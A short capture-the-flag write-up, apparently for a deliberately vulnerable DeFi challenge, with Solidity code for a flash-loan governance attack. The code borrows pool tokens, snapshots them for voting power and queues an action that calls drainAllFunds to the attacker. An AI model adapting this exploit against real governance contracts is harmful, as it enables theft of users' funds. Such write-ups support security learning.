This challenge is similar to the previous one. A governance contract accepting majority token holder decisions can be abused by taking a flash loan. We deposit the flash loan making our attacker a governance token whale which we can use to queue a governance action to drain all funds.

function attack() public {
    uint256 flashLoanBalance = token.balanceOf(address(pool));
    attackerEOA = msg.sender;

    // get flash loan
    pool.flashLoan(flashLoanBalance);
}

// called by ISelfiePool::flashLoan
function receiveTokens(
    address, /* tokenAddress */
    uint256 amount
) external {
    // received tokens => take a snapshot because it's checked in queueAction
    token.snapshot();

    // we can now queue a government action to drain all funds to attacker account
    // because it checks the balance of governance tokens (which is the same token as the pool token)
    bytes memory drainAllFundsPayload =
        abi.encodeWithSignature("drainAllFunds(address)", attackerEOA);
    // store actionId so we can later execute it
    actionId = governance.queueAction(
        address(pool),
        drainAllFundsPayload,
        0
    );

    // pay back to flash loan sender
    token.transfer(address(pool), amount);
}